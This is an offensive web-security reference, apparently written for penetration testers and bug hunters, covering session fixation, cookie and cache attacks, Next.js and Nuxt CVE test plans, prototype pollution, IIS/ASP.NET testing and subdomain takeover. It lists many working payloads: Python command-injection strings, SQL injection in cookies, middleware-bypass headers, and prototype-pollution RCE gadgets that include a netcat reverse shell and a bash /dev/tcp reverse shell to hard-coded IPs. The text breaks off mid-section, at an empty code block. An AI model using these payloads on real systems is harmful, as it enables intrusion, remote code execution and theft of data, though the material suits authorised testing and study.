# Web Modern Session & Defense Reference

Consolidated reference covering session-layer attacks (fixation, puzzling, cookie abuse), web/WebSocket cache attacks, modern-framework bugs (Next.js / Nuxt cache poisoning, prototype pollution, .NET/IIS/AEM), takeover classes (subdomain, DNS/NS, broken-link, dependency confusion), and the browser/server defense model (SOP, SameSite, CSP, WAF, TLS) with their bypasses. Read this when mapping or attacking session handling, cache behavior, framework-specific endpoints, supply-chain/DNS surface, or when you need to understand (and bypass) the security mechanisms in front of a target.

## Contents
- Session Fixation
- Session Puzzling (Session Variable Overloading)
- Cookie-Based Attacks — Checklist
- Web Cache Deception (WCD) & Web Cache Poisoning (WCP)
- WebSockets — Protocol & Security Model
- Next.js Cache-Poisoning & Middleware Bypass (CVEs)
- Nuxt Cache-Poisoning DoS (CVE-2025-27415)
- Prototype Pollution (client-side & server-side)
- Serialization in .NET
- ASP.NET Security Testing
- Hacking IIS Applications
- Subdomain Takeover
- DNS Dangling / NS Takeover
- Broken Link Injection / Hijacking
- Dependency Confusion (Supply-Chain Substitution)
- No Rate Limit (and bypasses)
- Exploiting Parser Flaws for Access Bypasses (email parser differentials)
- DoS — Exploiting WAF Request-Size Limits
- AEM (Adobe Experience Manager) CMS
- Website Security Mechanisms (overview)
- Cookie Flags & Prefixes
- SOP (Same-Origin Policy)
- Bypassing SameSite Cookie Restrictions
- CSP — Bypass Techniques
- WAF Bypassing Techniques
- SSL/TLS Certificate Lifecycle
- Tools, Extensions & Bookmarklets
- Bug Bounty Platforms / Programs

---

## Session Fixation

Attacker fixes/knows a session ID, forces it on the victim; once the victim logs in, the attacker reuses the same ID. Differs from hijacking: attacker already has the token and forces it, rather than stealing it. Root cause = app does NOT regenerate the session ID at login.

### Delivery techniques (depends on how app handles session tokens)
- **Session token in URL arg** — sent to victim in a hyperlink: `http://www.example.com/index.php?PHPSESSID=Attacker` (victim logs in via malicious URL).
- **Session token in hidden form field** — victim tricked into authenticating via an attacker-built login form (hosted on evil server or in HTML email).
- **Session ID in a cookie** — set/inject the cookie value (e.g. via CRLF/HTTP Response Splitting, or shared-computer pre-set).

### Local vector — repro (Romit example)
1. As attacker, visit target but **do NOT log in**; record the set cookies, e.g.:
   ```
   SANDBOX-XSRF-TOKEN=AAG02cId-yyza3k8uhQR7JKuB-4YOmhizkjM; romit.sandbox.session=s%3AEHm0kA9uwWYHayOwdRQXbuZWEIRIliQZ.ndejz36ofa52c9ENnApLuaLkMnTYCot3IiY1qdTvz0w;
   ```
2. Victim (2nd browser) sets those two cookies, then logs in.
3. Attacker reloads target in 1st browser (same cookies) → logged in as victim.

**Local exploitation scenarios:** chain with HTTP Response Splitting to set the cookie; or shared/public computers (library) — pre-visit, note cookies, walk away, victim logs in on same machine → attacker has the account.

### Local vector — Method 2 (EditThisCookie repro)
1. Install "EditThisCookie" Chrome add-on.
2. Log in to target (e.g. reddapi.com).
3. Export all cookies (copies to clipboard).
4. Log out; optionally close/reopen browser.
5. Revisit target WITHOUT logging in; import the saved cookie; refresh → logged in without credentials. Proves session ID is not rotated/invalidated on logout.

### Remote vector
Attacker is off-device: obtains a valid session ID from the server, then delivers it to the victim (phishing/social-eng/malicious link). Victim logs in with the attacker's ID → attacker accesses the session remotely. Example link:
```
http://www.example.com/index.php?PHPSESSID=Attacker
```

### Local vs Remote — distinction
- **Local:** attacker extracts/uses session ID within the victim's own environment (e.g. cookies left on a public machine) → access without victim credentials.
- **Remote:** attacker tricks victim into *using a known/attacker-controlled session ID* (phishing link carrying the ID), then reuses it from anywhere.

### Mitigations (both vectors)
- **Regenerate the session ID on login** (invalidates any previously-known ID — primary fix).
- Do NOT accept session IDs as GET/POST arguments.
- Expire previous sessions on logout; session timeouts on inactivity.
- Long, random, securely-stored session IDs; HTTPS-only transmission.
- IP tracking to validate session-request legitimacy (remote).
- Avoid logging in from public/untrusted devices; clear cookies on sensitive accounts (local).

Refs: OWASP Session_fixation; HackerOne #806577.

---

## Session Puzzling (Session Variable Overloading)

A single session variable serves multiple conflicting purposes across unrelated workflows → logic flaw enabling auth bypass / privilege escalation. Classic: `session['user']`/`session['username']` set during *password recovery*, later trusted for *authorization* without verifying actual login.

### Mechanics
1. **Variable reuse across contexts** — same var used in password-reset vs. account-access with different intended meaning.
2. **Insufficient validation** — authz checks rely on variable *presence*, not on completed authentication.
3. **Low detection profile** — uses legitimate features, looks like normal behavior to monitoring.
4. **MFA/2FA bypass** — manipulating post-auth session flags can circumvent 2FA.

### Example attack path
- Attacker starts password recovery for victim → app sets `session['username'] = victimUsername`.
- Without completing login, attacker hits the account page.
- If that page only checks `session['username']` existence → unauthorized access granted.

### Defenses
- Single-purpose session variables (never reuse across workflows).
- Safe init: explicit defaults `authenticated = false`, `username = null`.
- Flow isolation: keep admin and user sessions fully separate.
- Validate input before populating session variables.
- Catch via design/code review (logic flaws evade automated tools).

---

## Cookie-Based Attacks — Checklist

- [ ] **Sensitive data in cookies** — check for PII: email, sessionID, DOB, mobile/address, SSN, etc.
- [ ] **Cookie length violation → buffer overflow** — cookie longer than profiled length; attacker sends very long strings:
  ```
  GET  /default.ida?NNNN...NNNN%u9090%u6858%ucbd3%u7801%u9090%u6858%ucbd3%u7801%u9090%u6858%ucbd3%u7801%u9090%u9090%u8190%u00c3%u0003%u8b00%u531b%u53ff%u0078%u0000%u00=a
  ```
- [ ] **Arbitrary cookie injection** — via CRLF injection; can escalate privileges or leak stack traces on malfunction.
- [ ] **Mass assignment** — inject multiple user IDs into the same `user_id` parameter.
- [ ] **DoS — Cookie Bomb** — force server to process oversized cookies. Test: `https://target.com/index.php?param1=xxxxxxxxxxxxxxxxxxxxxx` then check cookies — if a cookie holds the `xxxx...` value, reflectable→bombable. (HackerOne #105363)
- [ ] **SQL injection in cookie** — intercept and inject SQL into cookie field (like GET/POST SQLi, but `;` and `,` act as delimiters — URL-encode them):
  ```
  Cookie: sessionId=xxxbad1fdc' order by 1#   (Normal)
  Cookie: sessionId=xxxbad1fdc' order by 2#   (Error)
  sqlmap -u "" --cookie="" -p "" --dbs
  ```
- [ ] **Parameter pollution** — `user_id=attacker&user_id=victim` in cookie → app may return victim data, both, or nothing.
- [ ] **Auth bypass** — access protected resource with cookies removed.
- [ ] **XSS** — if a cookie value (e.g. `name`) is reflected, set it to an XSS payload.
- [ ] **Insufficient session management** — session not expired on logout; overly long expiry; not expired on password reset/change; concurrent sessions allowed.
- [ ] **Privilege escalation:**
  - *Horizontal* — multi-org model; alter cookie to access another org/app.
  - *Vertical* — cookie encodes role; alter to elevate role.
  - *Similarly* — lower-user cookie to reach higher-user functions; org-1 cookie to reach org-2 functions.
- [ ] **Session puzzling** — same session var reused for multiple purposes → act as authenticated/privileged user.
- [ ] **Python code injection** (usable in cookie / content-type / path / parameter):
  ```
  eval(compile('for x in range(1):\n import time\n time.sleep(20)','a','single'))
  ```
- [ ] **OS command injection:**
  ```
  eval(compile("""for x in range(1):\n import os\n os.popen(r'COMMAND').read()""",'','single'))
  eval(compile("""__import__('os').popen(r'COMMAND').read()""",'','single'))
  __import__('os').popen('COMMAND').read()
  ```
  Multiple expressions via comma:
  ```
  str("-"*50),__import__('os').popen('COMMAND').read()
  ```
  URL-encoded variants:
  ```
  param=eval%28compile%28%27for%20x%20in%20range%281%29%3A%0A%20import%20time%0A%20time.sleep%2820%29%27%2C%27a%27%2C%27single%27%29%29
  param=eval%28compile%28%22%22%22for%20x%20in%20range%281%29%3A%5Cn%20import%20os%5Cn%20os.popen%28r%27COMMAND%27%29.read%28%29%22%22%22%2C%27%27%2C%27single%27%29%29
  param=eval%28compile%28%22%22%22__import__%28%27os%27%29.popen%28r%27COMMAND%27%29.read%28%29%22%22%22%2C%27%27%2C%27single%27%29%29
  param=__import__%28%27os%27%29.popen%28%27COMMAND%27%29.read%28%29
  ```
- [ ] **Insecure deserialization** — if cookie holds serialized objects (PortSwigger labs).
- [ ] Also test: Electronic Code Book, Pickle code execution, Cipher Block Chaining, File Inclusion, IDOR, Session Fixation, Padding Oracle, JWT attacks.

---

## Web Cache Deception (WCD) & Web Cache Poisoning (WCP)

- **Cache Poisoning:** attacker stores *malicious* content in cache → served to other users.
- **Cache Deception:** attacker causes *another user's sensitive* content to be cached, then retrieves it.
- **Cache key:** unique ID built from request components (varies per CDN — Akamai vs Cloudflare differ). Unkeyed inputs (headers/params the cache ignores but origin processes) are the poisoning surface.
- **Cache buster:** force fresh fetch from origin.
- **Cache server** = front-end CDN (Akamai/Cloudflare); **Web server** = back-end origin.

### Testing methodology
1. **Cache-key variation** — inspect `Age`, `X-Cache`, `Cf-Cache-Status` to confirm each request gets a distinct key.
2. **Cacheable responses** — check if responses keyed on user input / CSRF tokens / query params get cached (Burp + Reshaper extension).
3. **Header fuzzing** — case/format variations to find unkeyed headers → poisoning:
   ```
   X-Forwarded-Host
   X-FORWARDED-HOST
   x-forwarded-host
   X_Forwarded_Host
   X-Forwarded-Host :
   // Double Header
   X-Forwarded-Host
   X-Forwarded-Host
   ```
4. **Query-param fuzzing** — unkeyed params cache ignores but origin processes (`utm_.*`, `_method`).
5. **FatGET** — GET with a body.
6. **Cache-key normalization** — test unencoding of special chars.
7. **Path traversal** — `../`, `..%2F` to manipulate cache paths and cache sensitive responses.
8. **Static vs dynamic cache** — CDNs configured to cache paths broadly can cache normally-uncacheable content.
9. **Self-bug + sensitive response → deception** — combine self-XSS with cache deception payload chain: `.js -> file.js -> /.js -> /file.js -> .css`.
10. **Special chars / delimiters:**
    ```
    user\xFUZZ
    user\xFUZZ.js
    user%FUZZ
    user%FUZZ.js
    user%25%FUZZ
    user%25%FUZZ.js
    user%25%25%FUZZ
    user%25%25%FUZZ.js
    user%FUZZ%FUZZ
    user%FUZZ%FUZZ.js
    ```
    Delimiters: `;` `%00` `%0d` `%0a` `%09`
11. **Delimiter discrepancies → deception** — exploit cache-vs-origin parsing differences.
12. **Chain delimiter discrepancies + path traversal** — advanced deception.
13. **DoS testing** — poison cache to store error responses / invalid status codes (CPDoS).

### WCD payloads
```
example.com/nonexistent.css
example.com/%0nonexistent.css
example.com/%3Bnonexistent.css
example.com/%23nonexistent.css
example.com/%3Fname=valnonexistent.css
```
Prefer uncommon extensions (e.g. `.avif`). Real example (parser discrepancy at origin):
```
chat.openai.com/api/auth/session.css       -> 400
chat.openai.com/api/auth/session/test.css  -> 200   (sensitive session cached)
```

### Tools & debug headers
- **Randomizer** (Burp session config) — random tokens as cache busters.
- **Burp + Reshaper** — highlight cacheable responses.
- **Custom Burp columns:** `Age`, `Cf-Cache-Status`, `X-Cache`, `X-Cacheable`.
- **Intruder + NULL payloads** — detect short cache durations (<5s).
- **CDN debug headers:** Akamai `Pragma: akamai-x-check-cacheable`; Cloudflare/Fastly `Fastly-Debug: 1`.

### Notable HackerOne reports
- DoS on PayPal via cache poisoning — $9,700.
- Cache poisoning → user info (Postmates) — $500.
- Host-header cache poisoning → DoS (Shopify) — $2,900.
- HTTP request smuggling on Basecamp 2 → cache poisoning — $1,700.
- WCD → name/user_id enumeration (OLX tradus.com).
- WCD → gdtoken / CSRF-token disclosure (Glassdoor, Smule); WCD → XSS (Discourse, Algolia, QIWI).
- Refs: PortSwigger "practical web cache poisoning", "web cache entanglement", "gotta cache em all"; cpdos.org; usenix WCD (Mirheidari 2020/2022).

---

## WebSockets — Protocol & Security Model

- **Origin-based security** for browser clients; **no native authentication** — devs must roll their own.
- **Client→server masking:** 32-bit masking key per frame; `MASKED = MASK ^ DATA` (XOR). Purpose: protects against **cache poisoning** and **HTTP request smuggling**.
- Broadly supported: servers (Apache HTTPD, Nginx, IIS), proxies (HAProxy, Traefik, Varnish, Envoy), cloud WS API gateways/LBs.

### Detection / discovery
- Look for `Sec-WebSocket-Extensions: permessage-deflate` (compression) in handshake.
- Check `Sec-WebSocket-Protocol` for subprotocols.
- Grep client JS for `crypto.subtle`, `encrypt`, `decrypt`, and WS endpoint URLs.
- Monitor Upgrade requests in proxy; attempt connections to candidate URLs.

### Cross-Site WebSocket Hijacking (CSWSH)
- **SOP does NOT apply to WebSockets** → cross-origin read AND write possible.
- Cookies auto-sent on the WS handshake; if the server doesn't validate the **Origin header** at handshake, a malicious site opens an authenticated WS as the victim and sends/reads messages.
- Origin-check is frequently missing or poorly implemented → primary CSWSH bug.

### CORS / Origin bypasses (at handshake)
- `Origin: null`
- Pre-domain and post-domain wildcards
- Other Origin-header manipulation tricks.

### Authentication & IDOR checklist
- [ ] ID/GUID required in Upgrade request — [ ] guessable? [ ] leakable (minor IDOR)?
- [ ] No authentication during handshake.
- [ ] ID/GUID required in API messages — [ ] guessable? [ ] leakable?
- [ ] GraphQL **subscriptions** exposed w/o AuthN — path `/subscriptions` (often unauthenticated).
- Note: secure pattern = check AuthN only at handshake, via session cookies or tokens.

### Other WebSocket attack vectors
- **Injection via WS messages:** SQLi (JSON payloads with malicious WHERE), command injection (shell cmds + logical operators), XXE (DOCTYPE entity for file read), XSS (img-tag event handlers), SSRF (internal/metadata endpoints).
- **DoS:** connection floods, message-spam loops, compression-bomb (buffer allocation).
- **Race conditions:** Burp Turbo Intruder, THREADED engine, parallel messages → concurrent state modification.
- **WebSocket smuggling:** malformed Upgrade requests exploit partial validation in proxies, letting subsequent HTTP traffic reuse the upstream connection.

### Tools
- Burp Suite WebSocket support + Turbo Intruder.
- **PyCript-WebSocket** Burp extension (encryption/compression analysis).
- Browser DevTools for traffic inspection.

---

## Next.js Cache-Poisoning & Middleware Bypass (CVEs)

### Middleware Cache-Poisoning DoS (zhero_web_security, 2024)
Three server-side cache-poisoning DoS bugs. Prereq: a caching CDN that ignores `Vary`. All scored CVSS 7.5 (`AV:N/AC:L/PR:N/UI:N/A:H`). CDN behavior: Cloudflare ignores `Vary` except `accept-encoding`/images; CloudFront removes `Vary`; Akamai removes by default in some products.

The three vulnerabilities:
- **Middleware Prefetch — CVE-2023-46298**: `x-middleware-prefetch: 1` on an SSR prefetch returns empty JSON `{}`; once cached it blocks the page (DoS). Fixed v13.4.20-canary.13.
- **RSC payload poisoning**: RSC normally uses cache-buster `_rsc=randomValue` + `Vary: Rsc`. Sending `Rsc: 1` WITHOUT the `_rsc` buster poisons root pages with the RSC binary payload on CDNs that ignore `Vary: Rsc`. ($2000 bounty.)
- **Internal headers**: `x-invoke-status: 200` overwrites an error response to a cacheable 200 (serves the error page); `x-invoke-error: {"message":"test"}` injects custom JSON. Requires non-minimal/non-edge runtime + valid `invokePath`. ($3000 bounty.)

Testing methodology:
1. Fingerprint Next.js: `/api/`, `_next/` paths, `X-Powered-By: Next.js`. Detect CDN (`Server: cloudflare`) and confirm caching via repeated requests / `Cache-Control`.
2. Prefetch test: add `x-middleware-prefetch: 1` to GET of an SSR page → expect `{}`; re-request without header — still `{}` = poisoned.
3. RSC test: send GET with `Rsc: 1` (omit `_rsc`) → RSC binary; re-request without header — still RSC = poisoned. Confirm CDN ignores `Vary: Rsc`.
4. Internal-header test: ensure non-edge runtime; send `x-invoke-status: 200` (+ optional `x-invoke-error: {"message":"test"}`) → error page w/ 200; re-request to confirm cached.
- **Gotcha**: internal headers only work if CDN/proxy doesn't strip them. Nuclei: `h0tak88r/nuclei_templates/cves/CVE-2025-29927.yaml`.

### Cache-Poisoning Test Plan (CVE-2024-46982)
Targets SSR pages using `getServerSideProps` (e.g. `/dashboard`). Avoid dynamic routes like `/blog/[slug]`. Extract `buildID` and version (13.5.1–14.2.9) from `<script id="__NEXT_DATA__">`.

DoS via cache poisoning:
- **Test 1 — `__nextDataReq` param**: `GET /poc?__nextDataReq=1` → returns JSON `pageProps` (e.g. `{"userAgent":"..."}`). Re-request `/poc` w/o param; if JSON served = poisoned.
- **Test 2 — `x-now-route-matches` header**: `GET /poc?__nextDataReq=1` + header `x-now-route-matches: 1`. Verify `Cache-Control: s-maxage=1, stale-while-revalidate`; re-request `/poc` → JSON.
- **Test 3 — data route**: `GET /_next/data/{buildID}/poc.json` + `x-now-route-matches: 1` → JSON cached; `/poc` then serves JSON.
- **Safeguard**: if `Accept-Encoding` is in the cache key, test with `Accept-Encoding: none` to avoid impacting real users.

Stored XSS via cache:
- Find SSR pages that reflect request data (user-agent, cookies, CSRF token, locale, theme, session IDs).
- `GET /poc?__nextDataReq=1` with `User-Agent: <img src=x onerror=alert('test')>` + `x-now-route-matches: 1`.
- Verify cached `/poc` is `text/html` with payload; open in browser → alert fires.

Cache deception:
- If SSR reflects user-specific data (session cookies), use the above to cache a victim response, then fetch `/poc` to read sensitive data.
- Advisory: `GHSA-gp8f-8m3g-qvj9`. Nuclei: `CVE-2024-46982.yaml`.

### Middleware Bypass — CVE-2025-29927 (CVSS 9.1, Critical)
zhero_web_security + inzo_ (Mar 2025). Next.js 11.1.4–15.2.2. The `x-middleware-subrequest` header bypasses middleware → unauthorized access to protected routes, CSP bypass, cache-poison DoS. Fixed 15.2.3 and 14.2.25. Affects ALL versions using middleware.

Methodology:
1. Fingerprint Next.js + version from `<script id="__NEXT_DATA__">`. Identify middleware via redirects / CSP headers / protected routes (e.g. `/dashboard/admin`).
2. **Bypass pre-12.2**: `GET /dashboard/admin` with `x-middleware-subrequest: pages/_middleware` (or `pages/dashboard/_middleware`). Nested: `pages/dashboard/panel/_middleware`.
3. **Bypass 12.2–15.2.2**: `x-middleware-subrequest: middleware` or `src/middleware`.
4. **15.x payload** (exceed `MAX_RECURSION_DEPTH`, repeat 5x):
```
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
```
5. Verify: access granted (no redirect to login) / CSP headers missing.
6. **Cache-poison DoS**: target `/` or a rewritable route with no page; send `GET /` + bypass header → 404/500; re-request `/` to confirm cached error. Safeguard `Accept-Encoding: none`.
- **False positives**: no middleware, Vercel/Netlify (opt-in fix), 15.2.3+, 14.2.25+. Advisory: `GHSA-f82v-jwr5-mffw`.

---

## Nuxt Cache-Poisoning DoS — CVE-2025-27415

Nuxt 3.0.0–3.15.2 (Vue/Nitro). Lax URL regex lets query or hash force JSON `_payload.json` rendering on main routes → DoS when cached. Patched 3.16.0. Affects all non-Nitro pages.

### Methodology
1. Confirm Nuxt: `/api/`, `_nuxt/`, `<script id="__NUXT_DATA__">`. Confirm version 3.0.0–3.15.2 + CDN. Cache-key test: `GET /?test=1` vs `GET /` same response = params ignored.
2. **Query-based**: `GET /?poc=/_payload.json` → JSON payload, 200. Re-request `/`; JSON served = poisoned.
3. **Hash-based** (via proxy): `GET /#/_payload.json` → JSON, 200. Re-request `/`. Fails if CDN encodes hash (`%23/_payload.json` → 404).
- Safeguard: `Accept-Encoding: none` if in cache key. Automate requests ~1s after cache expiry.
- **False positives**: Nitro `/api`, 3.16.0+, no CDN, params in cache key. Advisory: `GHSA-jvhm-gjrh-3h93`.

---

## Prototype Pollution

JS objects inherit from a prototype (`Object.prototype`, `String.prototype`, ...). Property lookup walks the prototype chain up to `Object.prototype`. PP = attacker adds/modifies properties on a global prototype, inherited by all objects.
- **Arises** when an app merges user-controllable objects into an existing object without sanitizing keys (e.g. `targetObject.__proto__.evilProperty = 'payload'`).
- **Sources**: URL params (`?__proto__[foo]=bar`), JSON input with `__proto__` keys, web messages.
- **Sinks**: code that uses polluted props without validation → DOM XSS or server RCE.
- **Gadget**: a controllable config property, e.g. `let transport_url = config.transport_url || defaults.transport_url;` → force malicious script load.

### Client-Side Prototype Pollution

Finding sources manually:
1. Inject via query/fragment/JSON: `vulnerable-website.com/?__proto__[foo]=bar`
2. Inspect in console: `Object.prototype.foo`
3. Try dot notation: `vulnerable-website.com/?__proto__.foo=bar`
4. If direct injection fails, try constructor-based vectors.

Identifying gadgets — intercept response in Burp, insert a `debugger` at script start, then trace property access:
```javascript
Object.defineProperty(Object.prototype, 'YOUR-PROPERTY', {
    get() {
        console.trace();
        return 'polluted';
    }
})
```
Resume, follow stack traces, step into sinks like `innerHTML` / `eval()`.

Exploitation:
- **Via constructor** (no `__proto__`):
```
constructor.[prototype][foo]=bar
constructor.prototype.foo=bar
Object.constructor.prototype.evilProperty="evilPayload"
```
- **Bypass flawed recursive key stripping** (filter removes inner string once):
```
https://example.com/?__pro__proto__to__[foo]=bar
https://example.com/?constconstructorructor[prototype][foo]=bar
https://example.com/?constconstructorructor.protoprototypetype.foo=bar
```
- **DOM XSS gadget** (prop loaded as HTML attribute):
```
https://example.com/?__proto__[source_url]=data:,alert(1);
```
- PP can bypass HTML sanitizers (`sanitize-html`, `DOMPurify`) via gadgets.
- **Tools**: ppfuzz, ppmap, proto-find, PPScan (browser ext), DOM Invader (Burp).

### Server-Side Prototype Pollution (SSPP)

Harder than client-side: no source/devtools, DoS risk, pollution persists for the whole process lifecycle → use non-destructive tests.

Payloads (JSON body, `content-type: application/json`):
```json
{"name":"john","email":"john@example.com","__proto__":{"foo":"bar"}}
```
Constructor variant:
```json
{"name":"john","__proto__-alt":"","constructor":{"prototype":{"foo":"bar"}}}
```
Sanitizer bypass: `__pro__proto__to__` and `constconstructorructor` as keys.

Detection:
- **Reflection**: inject `__proto__:{foo:"bar"}`; if response echoes `"foo":"bar"` at top level = polluted.
- **Two-key test**: send `__proto__` and `__proto__x`. If `__proto__x` reflects but `__proto__` doesn't → selective object reflection = candidate. Props persisting after removal = object persistence.
- **OAST via NODE_OPTIONS** (DNS callback):
```json
{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=id.oastify.com"}}
```
Windows variant: `"NODE_OPTIONS":"--inspect=id\"\".oastify\"\".com"`
- Other probe knobs: param limits, query-prefix handling, dot-notation allowance, content-type variation, JSON spacing, exposed headers, OPTIONS response.

Exploitation:
- **Privilege escalation**: `{"__proto__":{"isAdmin":true}}`
- **JSON spaces override** (detectable formatting change): `{"__proto__":{"json spaces":10}}`
- **Status code override**: `{"__proto__":{"status":555}}`
- **RCE via child_process**:
```json
"__proto__":{"shell":"node","NODE_OPTIONS":"--inspect=evil\"\".com"}
```
- **RCE via spawn()/fork() execArgv**:
```json
"__proto__":{"execArgv":["--eval=require('child_process').execSync('rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 4444 >/tmp/f')"]}
```
- **Kibana CVE-2019-7609**:
```
.es(*).props(label.__proto__.env.AAAA='require("child_process").exec("bash -i >& /dev/tcp/192.168.0.136/12345 0>&1");process.exit()//')
.props(label.__proto__.env.NODE_OPTIONS='--require /proc/self/environ')
```
- **RCE via EJS gadget**:
```json
{"__proto__":{"client":1,"escapeFunction":"JSON.stringify; process.mainModule.require('child_process').exec('id | nc localhost 4444')"}}
```
- **Env var overwrite + self-require**:
```json
"constructor":{"prototype":{"env":{"xyz":"require('child_process').execSync('whoami').toString()"},"NODE_OPTIONS":"--require /proc/self/environ"}}
```

---

## Serialization in .NET

Three mechanisms: Binary (`[Serializable]` + `BinaryFormatter`), XML (`XmlSerializer`, `[XmlRoot]`/`[XmlElement]`), JSON (`System.Text.Json` / `Newtonsoft.Json`). Custom control via `ISerializable` (`GetObjectData` + protected deserialization ctor).
- **Security**: insecure deserialization of untrusted input → RCE. Only mark trusted classes `[Serializable]`.
- **Gotcha**: `BinaryFormatter` is insecure and deprecated since .NET 5 — prefer JSON/XML. Untrusted `BinaryFormatter.Deserialize` is the classic RCE primitive (pairs with ViewState/machineKey gadget chains below).

---

## ASP.NET Security Testing

### Fuzzing — extensions & high-value files
Extensions: `xml, txt, zip, 7z, dll, ashx, asmx, svc, html, htm, js, json`. Sample hits: `Api.zip, Wwwroot.zip, Bin.7z, Web.dll, Login.htm, Accesses.txt, appsettings.json, UploadHandler.ashx, File_Manager.asmx, Service1.svc`.
```bash
ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u https://target.example/FUZZ -D -e .php,.html,.bak -t 40
```
fuzzuli (predictable backup-file names):
```bash
go install -v github.com/musana/fuzzuli@latest
echo https://target | fuzzuli -mt shuffle      # also: regular, withoutdots, withoutvowels, withoutdv, reverse, all
```

### Overlooked ASP paths
```
/OBJ/Debug    intitle:"index of /obj"
APPname.dll, APPNAME.FUZZ.dll, Web.dll, WebConfig.txt, Web.xml   (*.DLL *.TXT *.XML)
/XML/ -> FUZZService.EXT | AppNameService.EXT | AppName.EXT ; Login.asmx, admin.asmx, FileTransferService.svc
        FUZZ /XML/ with XSL ext -> /xml/SupportAuth.xsl   (*.XML *.XSL *.ZIP)
/WebServices/ -> Config.xml, Export.zip, Login.XSL ; SUPPORTTOKENINTERNAL on SupportAuth.aspx   (*.ASMX *.SVC)
```

### Auth bypass via session/cookie quirks
- `/Backup/` 403 when `web.config` has `<deny users="?" />` (anonymous denied) — supply an UNAUTH `ASP.NET_SessionId=X`; if deny ≠ anonymous, `/backup/` → 200.
- `/UsersInfo.ashx` 302 when `Request.Cookies[".ASPXAUTH"] == null` — send a bogus `.ASPXPath=X` cookie; if check is `!= null`, → 200.
- Scenario: `/Hdownload.ashx`→302; visit `/Login.aspx` to obtain `.ASPXPATH=` cookie param; replay `/Hdownload.ashx` + `.ASPXPATH=` → bypassed.

### WAF bypass via cookieless sessions `S(x)`
- WAF blocks `/admin/login.ASPX` to external IPs → request `/admin/S(X)/login.ASPX` → 200 OK (cookieless-session path segment defeats path-based ACL).

### Secrets in ASP.NET JS files
- Fuzz JS in `/, /js, /Javascript, /include`. Critical names: `appsettings.js, Config.js, debug.js, service-worker-assets.js`.

---

## Hacking IIS Applications

### Recon / fingerprinting
- Cookies: `ASP.NET_SessionId`, `ASPSESSION`. Headers: `X-AspNet-Version`, `X-Powered-By: ASP.NET`. HTML: `<input name="__VIEWSTATE">`. URL: `\.aspx?($|\?)`.
- Shodan: `http.title:"IIS"`, `Ssl:"Company Inc." http.title:"IIS"`, `Ssl.cert.subject.CN:"company.in" http.title:"IIS"`.
- Ports: `naabu -host iis.target.com`. Bruteforce ext: `.aspx .ashx .wsdl .wadl .asmx .xml .zip .txt`.

### HTTPAPI 2.0 / VHost hopping
- `HTTPAPI ERROR 404` → grab subdomain from cert CN, edit Host header to reach it.
- Found `apply.company.com` (IIS) → vhost-enum (ffuf/intruder) → discovered `mssql.company.com` → MSSQL access.

### Local File Disclosure → DLL → RCE
```
DownloadCategoryExcel?fileName=../../web.config
DownloadCategoryExcel?fileName=../../global.asax
DownloadCategoryExcel?fileName=../../bin/Company.Web.Api.dll   (namespaces from web.config <add namespace=.../>)
```
- LFD→RCE: pull `validationKey`+`decryptionKey` (machineKey) from `web.config` → forge `__VIEWSTATE` → insecure deserialization → RCE. Tool: `github.com/0xacb/viewgen` (also ysoserial.net). XXE-with-local-DTD trick for file read.
- Leaked ZIP with DLLs → decompile with dnSpy (`github.com/dnSpy/dnSpy`) or JetBrains decompiler back to source.

### ASP.NET XSS
- Try login pages, redirects, forms, dynamic URL construction (`~/images/`). Cookieless-path XSS payload:
```
/(A(%22onerror='alert%60123%60'test))/
```

### IIS short-name (tilde `~`) enumeration
- Detect/exploit 8.3 short names; partial names fuzzy-match to full (`LIDSDI → LIDFUZZ`, `EASYFI → EASYFUZZ`).
```
shortscan https://apply.company.com/
ffuf -w wordlist.txt -D -e asp,aspx,ashx,asmx -t 100 -c -u https://apply.company.com/lidsFUZZ
ffuf -w iis.txt -u https://example.com/shortnameFUZZ
```
- Tools: `github.com/irsdl/IIS-ShortName-Scanner`; Nuclei `fuzzing/iis-shortname.yaml`. Generate charset wordlists: `./crunch 0 3 abcdefghijklmnopqrstuvwxyz0123456789 -o 3char.txt`.
- Wordlists: SecLists `IIS.fuzz.txt`, `iisfinal.txt`, `orwagodfather/WordList/iis.txt`.
- **Ignore dirs** (8.3 noise): `ASPNET~1, DEFAULT~1.ASP, DEFAULT~1.CSS, GLOBAL.ASA, GLOBAL.ASP, GLOBAL.CS, MASTER.CS, WEB.CON`.

---

## Subdomain Takeover

Dangling DNS record (CNAME/A) pointing to a deprovisioned third-party service that an attacker can re-claim, serving content under the victim's subdomain.

### Detection workflow
- [ ] Run `subjack`: `subjack -w <subdomain_list> -o results.txt -ssl -c fingerprints.json`
- [ ] Resolve where the record points before claiming: `dig <subdomain>` (check CNAME target / NXDOMAIN / service fingerprint)
- [ ] Nuclei `takeovers` templates
- [ ] Cross-reference fingerprints + claim instructions: `can-i-take-over-xyz` (github.com/EdOverflow/can-i-take-over-xyz) and 0xpatrik.com/takeover-proofs
- [ ] PoC must be a minimal proof page (per 0xpatrik takeover-proofs) — claim the resource, serve a benign marker, do not host malicious content.

### Impact / chains
- Authentication bypass via SSO when the taken-over subdomain is an OAuth/SSO host (e.g. Uber `auth.uber.com` via `saostatic.uber.com`; UBNT SSO via `ping.ubnt.com`).
- S3-bucket dangling records (e.g. Starbucks `happymondays`, unsecured S3 buckets).
- CloudFront distribution misclaim (`cdn.grab.com`), Fastly CDN (`fastly.sc-cdn.net`), Pantheon, HubSpot, Tokopedia (bought expiring domain).
- Wildcard subdomain takeover (Uber) maximizes blast radius.

### Notable payouts (HackerOne)
- Roblox subdomain-takeover → auth bypass, $2500.
- Uber `saostatic.uber.com` → auth.uber.com bypass, $5000.
- Snapchat `fastly.sc-cdn.net`, $3000.
- Starbucks: many at $2000 each (datacafe-cert, mydailydev, productioncontroller, svcgatewayus, wfmnarptpc, etc.).

---

## DNS Dangling / NS Takeover

Attacker gains control of a domain's authoritative **Name Server (NS)** records — far higher blast radius than subdomain takeover because it controls *all* DNS resolution for the domain and every subdomain.

### NS vs subdomain takeover
- Subdomain takeover: single subdomain via dangling CNAME to unclaimed service.
- NS takeover: whole-domain control via NS pointing to an **expired/unregistered nameserver domain**, misconfigured DNS provider, or stale delegation after provider migration. Impact = full traffic redirect, email/API interception, service replacement.

### Causes
- NS records pointing to nameservers hosted on expired/unregistered domains.
- DNS providers with weak validation allowing nameserver re-claim.
- Improper delegation (old NS records left after provider change).

### Testing
```bash
